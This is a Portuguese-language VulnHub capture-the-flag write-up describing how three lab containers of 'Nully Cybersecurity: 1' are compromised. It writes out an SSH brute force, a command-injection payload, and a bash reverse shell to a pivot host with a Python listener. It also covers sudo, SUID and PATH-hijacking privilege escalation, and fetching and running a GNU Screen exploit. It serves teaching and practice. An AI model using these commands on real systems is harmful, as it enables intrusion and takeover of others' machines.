# Nully Cybersecurity: 1 — Write-up (VulnHub)

Write-up completo da máquina **[Nully Cybersecurity: 1](https://www.vulnhub.com/entry/nully-cybersecurity-1,549/)** do VulnHub, criada por **laf3r** e publicada a 6 de setembro de 2020. O objetivo é obter **root nos três servidores** da empresa fictícia Nully Cybersecurity: Mail, Web e Database.

| | |
|---|---|
| **Plataforma** | [VulnHub](https://www.vulnhub.com/entry/nully-cybersecurity-1,549/) |
| **Autor** | laf3r |
| **Dificuldade** | Easy–Intermediate |
| **Técnicas** | Brute force, pivoting, exploração web, escalada de privilégios (sudo, SUID, PATH hijacking, CVE) |
| **Máquina atacante** | Kali Linux (192.168.173.131) |
| **Alvo** | 192.168.173.135 (rede interna Docker 172.17.0.0/16) |

> Este write-up resulta do teste de penetração que fiz num projeto académico de Cloud e Cibersegurança, em que a VM fornecida era a Nully Cybersecurity do VulnHub. Toda a exploração foi feita num ambiente de laboratório isolado.

---

## Índice

- [Arquitetura e caminho de ataque](#arquitetura-e-caminho-de-ataque)
- [Regras do desafio](#regras-do-desafio)
- [Flag 1 — Mail Server](#flag-1--mail-server)
- [Flag 2 — Web Server](#flag-2--web-server)
- [Flag 3 — Database Server](#flag-3--database-server)
- [Resumo das vulnerabilidades](#resumo-das-vulnerabilidades)
- [Lições aprendidas](#lições-aprendidas)

---

## Arquitetura e caminho de ataque

![Arquitetura da rede e caminho de ataque](images/00_rede.png)

A VM corre três containers Docker numa rede interna plana. Só o **Mail Server** está exposto (portas 110 e 2222). O Web Server e a Database Server só são alcançáveis depois de comprometer o Mail Server e usá-lo como **pivot**.

| IP interno | Host | Serviços |
|---|---|---|
| 172.17.0.1 | Gateway Docker | — |
| 172.17.0.2 | Gestão (fora de âmbito) | Portainer 9000, Nagios NSCA 8000 |
| 172.17.0.3 | Database Server | vsftpd 3.0.3 (21), OpenSSH 8.2p1 (22) |
| 172.17.0.4 | Mail Server | Dovecot POP3, OpenSSH (exposto na 2222) |
| 172.17.0.5 | Web Server | Apache 2.4.41 (80), OpenSSH 8.2p1 (22) |

---

## Regras do desafio

A página na porta 80 define as regras e dá as credenciais iniciais:

![Página com as regras](images/02_pagina_regras.png)

1. Não atacar as portas 80, 8000 e 9000.
2. Não usar exploits de kernel.
3. Não fazer brute force a passwords de root.

Ponto de partida: `pentester:qKnGByeaeQJWTjj2efHxst7Hu0xHADGO` para o email na porta 110.

---

## Flag 1 — Mail Server

### 1. Descoberta do alvo

```bash
sudo arp-scan -I eth1 -l
```

![arp-scan](images/01_arpscan.png)

O prefixo MAC `00:0C:29` identifica uma VM convidada do VMware: **192.168.173.135**. Os hosts com o prefixo `00:50:56` são a infraestrutura do VMware.

### 2. Varrimento de portas

```bash
sudo nmap -sV -p- --exclude-ports 80,8000,9000 192.168.173.135 -oN nmap.txt
```

![nmap](images/03_nmap.png)

- **110/tcp**: Dovecot pop3d
- **2222/tcp**: OpenSSH 8.2p1 Ubuntu 4 (SSH numa porta não-standard)

### 3. Leitura do email por POP3

```bash
nc 192.168.173.135 110
USER pentester
PASS qKnGByeaeQJWTjj2efHxst7Hu0xHADGO
LIST
RETR 1
```

![POP3](images/04_pop3.png)

O Bob Smith, administrador do servidor, diz que se esqueceu da password mas que **"era simples"**. Com isto temos um utilizador provável (`bob`) e a indicação de uma password fraca.

### 4. Brute force dirigido ao SSH

Em vez do rockyou completo (14 milhões de entradas), construí uma wordlist dirigida: nome + ano de nascimento.

```bash
grep -i '^bobby19' /usr/share/wordlists/rockyou.txt > wordlist_bobby.txt   # 48 entradas
hydra -l bob -P wordlist_bobby.txt ssh://192.168.173.135 -s 2222 -t 4 -f -V
```

![Hydra](images/05_hydra.png)

**`bob:bobby1985`**, encontrada em cerca de 6 segundos.

### 5. Enumeração do sudo

```bash
ssh bob@192.168.173.135 -p 2222
sudo -l
ls -l /opt/scripts/check.sh
```

![sudo -l bob](images/06_sudo_bob.png)

O bob pode correr `/bin/bash /opt/scripts/check.sh` como **my2user** sem password, e **o script pertence ao próprio bob**.

### 6. Escalada para my2user

```bash
echo '/bin/bash -p' >> /opt/scripts/check.sh
sudo -u my2user /bin/bash /opt/scripts/check.sh
```

![my2user](images/07_my2user.png)

### 7. Root com GTFOBins (zip)

O my2user pode correr `/usr/bin/zip` como root:

```bash
sudo -l
TF=$(mktemp -u)
sudo -u root /usr/bin/zip $TF /etc/hosts -T --unzip-command="sh -c /bin/bash"
cat /root/1_flag.txt
```

![Flag 1](images/08_root_flag1.png)

> **Flag 1:** `2c393307906f29ee7fb69e2ce59b4c8a`

---

## Flag 2 — Web Server

### 1. Reconhecimento interno a partir do Mail Server

O Mail Server tem uma interface na rede Docker (172.17.0.4) e **já traz o nmap instalado**:

```bash
hostname -I
nmap -sn 172.17.0.0/24
nmap -sS -sV -sC -p- -T4 172.17.0.5
```

![Rede interna](images/09_rede_interna.png)

### 2. Levar o gobuster para dentro da rede

O Mail Server não tem acesso à Internet, por isso não dá para instalar nada com `apt`. O gobuster da Kali é **dynamically linked** e depende de uma glibc mais recente do que a do Ubuntu 20.04:

![gobuster dinâmico](images/10_gobuster_dinamico.png)

A solução foi usar o **binário oficial do GitHub, que é estático**, e copiá-lo por scp:

```bash
wget https://github.com/OJ/gobuster/releases/latest/download/gobuster_Linux_x86_64.tar.gz
tar xzf gobuster_Linux_x86_64.tar.gz gobuster
scp -P 2222 gobuster /usr/share/wordlists/dirb/common.txt bob@192.168.173.135:/tmp/
```

No Mail Server:

```bash
/tmp/gobuster dir -u http://172.17.0.5/ -w /tmp/common.txt -t 10
```

![gobuster](images/11_gobuster.png)

Encontrou `/ping` (com directory listing) e `/robots.txt`. **Não existe `nc`** no Mail Server, só `curl`, `wget` e `python3`.

### 3. Command Injection

```bash
curl -s http://172.17.0.5/ping/For-Oscar.txt
curl -s -G http://172.17.0.5/ping/ping.php --data-urlencode "host=127.0.0.1 -c1; id"
```

![Command Injection](images/12_cmdi.png)

O `ping.php` faz `exec("ping -c 4 " . $_GET['host'])` sem qualquer validação.

### 4. Reverse shell com listener em Python

Como não há netcat, o listener foi feito em Python no Mail Server:

```bash
python3 -c "
import socket,sys,threading
s=socket.socket();s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
s.bind(('0.0.0.0',4444));s.listen(1);print('[*] A escutar na porta 4444...')
c,a=s.accept();print('[+] Ligacao recebida de',a)
def rx():
    while True:
        d=c.recv(4096)
        if not d: break
        sys.stdout.write(d.decode(errors='ignore'));sys.stdout.flush()
threading.Thread(target=rx,daemon=True).start()
for l in sys.stdin: c.send(l.encode())
"
```

Noutra sessão, dispara-se a reverse shell para o Mail Server (172.17.0.4), porque o Web Server não alcança a Kali:

```bash
curl -s -G http://172.17.0.5/ping/ping.php --data-urlencode "host=127.0.0.1 -c1; bash -c 'bash -i >& /dev/tcp/172.17.0.4/4444 0>&1'"
```

![Reverse shell](images/13_revshell.png)

### 5. python3 com SUID do oscar

```bash
find / -perm -4000 -type f 2>/dev/null
ls -l /usr/bin/python3*
```

![SUID python3](images/14_suid_python.png)

O `/usr/bin/python3` **não é o symlink habitual**: é uma cópia com SUID que pertence ao **oscar** (euid 1000).

```bash
/usr/bin/python3 -c 'import os; os.setreuid(1000,1000); os.execv("/bin/bash", ["bash","-p","-i"])'
```

> **Dica:** sem o `-i`, a bash não é interativa e fecha quando se colam vários comandos de uma vez. Aconteceu-me na primeira tentativa.

### 6. PATH hijacking no current-date (SUID root)

O binário `/home/oscar/scripts/current-date` tem SUID root e chama `system("date")` sem caminho absoluto:

```bash
cd /tmp
echo '/bin/bash -p' > /tmp/date
chmod +x /tmp/date
export PATH=/tmp:$PATH
/home/oscar/scripts/current-date
```

![Oscar e PATH hijacking](images/15_oscar_path.png)

![Flag 2](images/16_root_flag2.png)

> **Flag 2:** `7afc7a60ac389f8d5c6f8f7d0ec645da`

---

## Flag 3 — Database Server

### 1. FTP anónimo

A partir do Mail Server (root):

```bash
ftp 172.17.0.3        # utilizador: anonymous, password vazia
cd pub/.folder
get .backup.zip
get file.txt          # "nothing there?" — pista falsa
```

![FTP](images/17_ftp.png)

### 2. Quebrar o ZIP

Na Kali:

```bash
zip2john backup.zip > zip_hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt zip_hash.txt
unzip backup.zip && cat creds.txt
```

![John](images/18_john.png)
![Credenciais](images/19_creds.png)

Password do ZIP: **`1234567890`**. Credenciais encontradas: **`donald:HBRLoCZ0b9NEgh8vsECS`**.

### 3. SSH com ProxyJump, sem proxychains

```bash
ssh -J bob@192.168.173.135:2222 donald@172.17.0.3
find / -perm -4000 -type f 2>/dev/null
screen -v
```

![GNU Screen SUID](images/20_screen.png)

`/usr/bin/screen-4.5.0` tem SUID root e é **vulnerável à CVE-2017-5618**. O alvo tem `gcc` e `wget`.

### 4. Exploit 41154

```bash
searchsploit screen 4.5.0
searchsploit -m 41154
head -40 41154.sh        # rever sempre o código antes de executar
```

![searchsploit](images/21_searchsploit.png)

A Database Server não alcança a Kali, mas alcança o Mail Server, por isso o ficheiro é servido a partir daí:

```bash
# Mail Server
python3 -m http.server 8888
# Database Server
cd /tmp && wget http://172.17.0.4:8888/41154.sh -O exploit.sh
chmod +x exploit.sh && ./exploit.sh
```

![wget](images/22_wget.png)
![Exploit](images/23_exploit.png)

Os avisos do gcc (`implicit declaration`) e a mensagem `cannot be preloaded ... ignored` são normais. No fim do exploit fica-se com uma shell `#`.

![Flag 3](images/24_root_flag3.png)

> **Flag 3:** `6cb25d4789cdd7fa1624e6356e0d825b`

---

## Resumo das vulnerabilidades

| Host | Vulnerabilidade | Técnica |
|---|---|---|
| Mail | POP3 sem TLS | Credenciais em texto claro |
| Mail | Password fraca + SSH sem limite de tentativas | Hydra com wordlist dirigida |
| Mail | sudo sobre script editável pelo utilizador | Edição do `check.sh` |
| Mail | sudo zip como root | GTFOBins `--unzip-command` |
| Web | Directory listing + robots.txt | Descoberta de `/ping` |
| Web | OS Command Injection (CWE-78) | Reverse shell |
| Web | python3 com SUID (CWE-250) | `setreuid` → oscar |
| Web | `system()` sem caminho absoluto (CWE-426) | PATH hijacking → root |
| DB | FTP anónimo | Download de `.backup.zip` |
| DB | Credenciais em claro com cifra ZIP fraca | John the Ripper |
| DB | GNU Screen 4.5.0 SUID | CVE-2017-5618 (Exploit-DB 41154) |
| Todos | Rede Docker plana | Pivoting pelo Mail Server |

---

## Lições aprendidas

- **O proxychains não funciona com binários Go estáticos** como o gobuster, porque estes ignoram o `LD_PRELOAD`. Fazer port forwarding com `ssh -L`, usar `ssh -J` ou correr as ferramentas no próprio pivot é mais fiável.
- **O nmap através de SOCKS só faz TCP connect** e dá falsos negativos. Correr o nmap dentro da rede interna resolveu o problema.
- **Antes de transferir um binário para o alvo, convém verificar com `file` se é estático.**
- **Na falta de netcat, o Python serve de listener.**
- **Num pentest a sério, os artefactos criados devem ser limpos** (scripts alterados, binários em `/tmp`, etc.). Aqui o ambiente foi reposto a partir de um snapshot.

---

## Ferramentas

`arp-scan` · `nmap` · `netcat` · `hydra` · `gobuster` · `curl` · `python3` · `ftp` · `zip2john` / `john` · `searchsploit` · `ssh -J`

## Referências

- [Nully Cybersecurity: 1 — VulnHub](https://www.vulnhub.com/entry/nully-cybersecurity-1,549/)
- [GTFOBins — zip](https://gtfobins.github.io/gtfobins/zip/)
- [Exploit-DB 41154 — GNU Screen 4.5.0 LPE](https://www.exploit-db.com/exploits/41154)
- [Gobuster releases](https://github.com/OJ/gobuster/releases)

---

*Autor: Tomás Correia — feito apenas para fins educativos, num ambiente de laboratório.*
